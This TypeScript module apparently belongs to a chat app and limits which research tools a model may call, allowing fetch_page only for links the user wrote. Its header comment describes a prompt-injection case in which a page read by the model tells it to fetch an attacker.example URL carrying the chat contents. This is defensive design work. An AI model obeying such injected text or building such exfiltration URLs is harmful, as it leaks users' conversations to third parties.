import type { Message } from '../src/types.ts'
import { RESEARCH_PLUGIN } from './memory.ts'

/**
 * Which research tools a turn may use (OWASP LLM02/LLM06).
 *
 * Every deep-research tool but one talks only to fixed services: Brave or
 * Tavily, and Wikipedia. fetch_page goes wherever the model says, so a page
 * the model read could tell it to "fetch" https://attacker.example/?d=<the
 * chat>. So fetch_page is offered only when you wrote a link in this chat,
 * and lm-chat runs it itself (a call the model wrote as text) only for a link
 * you wrote.
 */

/** deep-research's tools that reach only fixed services. A tool it adds later is left out until listed here. */
export const RESEARCH_TOOLS = ['research', 'web_search', 'wikipedia_search', 'current_datetime']
export const FETCH_TOOL = 'fetch_page'

export interface Integration {
  type: 'plugin'
  id: string
  allowed_tools?: string[]
}

/** The http(s) links in some text, without the punctuation a sentence puts after them. */
export function linksIn(text: string): string[] {
  return [...text.matchAll(/https?:\/\/[^\s<>"'`]+/gi)].map((m) => m[0].replace(/[.,;:!?)\]}]+$/, ''))
}

/** The links you wrote in this chat: in this message and your earlier ones. */
export function yourLinks(text: string, history: Message[]): string[] {
  return [...new Set([...history.filter((m) => m.role === 'user').flatMap((m) => linksIn(m.text ?? '')), ...linksIn(text)])]
}

/** deep-research as this turn offers it: fetch_page only when you've written a link. */
export function researchIntegration(links: string[]): Integration {
  return { type: 'plugin', id: RESEARCH_PLUGIN, allowed_tools: links.length ? [...RESEARCH_TOOLS, FETCH_TOOL] : [...RESEARCH_TOOLS] }
}

/**
 * The plugins that may run `call` this turn, or why none may: a plugin
 * offered with an allowed_tools list runs only those, and fetch_page runs
 * only on a link you wrote.
 */
export function pluginsFor(
  call: { name: string; args: Record<string, unknown> },
  integrations: Integration[],
  links: string[],
): { plugins: string[] } | { refused: string } {
  const plugins = integrations.filter((i) => !i.allowed_tools || i.allowed_tools.includes(call.name)).map((i) => i.id)
  if (!plugins.length) return { refused: `${call.name} isn't offered in this chat.` }
  if (call.name === FETCH_TOOL) {
    const url = typeof call.args.url === 'string' ? call.args.url.trim() : ''
    if (!links.includes(url)) return { refused: `lm-chat reads only links you wrote in this chat, and ${url || 'that'} isn't one of them.` }
  }
  return { plugins }
}
